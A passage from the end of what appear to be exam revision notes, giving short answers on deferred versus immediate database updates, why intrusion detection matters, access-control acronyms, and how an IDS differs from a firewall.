**Brief:**
- **Deferred:** Changes written at commit only
- **Immediate:** Changes written before commit

---

## Q62. Why IDS Important

Same as Q42.

**Brief:** Real-time threat detection, compliance, forensics, early warning, policy enforcement.

---

## Q63. Full Forms

- **MAC:** Mandatory Access Control
- **DAC:** Discretionary Access Control
- **RBAC:** Role-Based Access Control
- **ReBAC:** Relationship-Based Access Control
- **LBAC:** Label-Based Access Control
- **ABAC:** Attribute-Based Access Control

---

## Q64. IDS vs Firewall

Same as Q41.

**Brief:**
- **IDS:** Detects, alerts (passive)
- **Firewall:** Blocks, prevents (active)

---

This completes all questions from the document!
